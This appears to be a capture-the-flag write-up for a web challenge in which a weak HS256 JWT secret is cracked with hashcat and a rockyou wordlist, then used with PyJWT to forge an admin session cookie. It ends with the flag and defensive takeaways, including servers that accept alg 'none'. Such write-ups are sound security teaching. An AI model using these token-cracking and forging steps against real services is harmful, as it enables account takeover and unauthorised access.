---
title: "Example CTF 2026 — cookie-monster"
category: writeups
date: 2026-03-14
excerpt: "A forged JWT and a weak secret were all that stood between us and the admin panel."
tags: [writeup, web]
author: wumrm
---

## Challenge

> **Category:** web · **Points:** 250 · **Solves:** 87

*"Only the admin gets the good cookies."* — We get a small login page and an account with no privileges.

## Recon

After logging in, the server sets a `session` cookie that looks like a JWT:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.<signature>
```

Decoding the payload gives `{"user":"guest","role":"user"}`. It is signed with `HS256`, so if the secret is weak we can forge our own token.

## Solution

1. Crack the secret with a wordlist:

```bash
hashcat -m 16500 token.txt rockyou.txt
# ...:sandworm
```

2. Sign a new token with `role: admin`:

```python
import jwt

token = jwt.encode({"user": "guest", "role": "admin"}, "sandworm", algorithm="HS256")
print(token)
```

3. Replace the cookie and open `/admin`.

## Flag

`flag{w34k_s3cr3ts_m4k3_g00d_c00k13s}`

## Takeaways

- Never sign JWTs with guessable secrets.
- Check `alg` handling too: some servers still accept `none`.
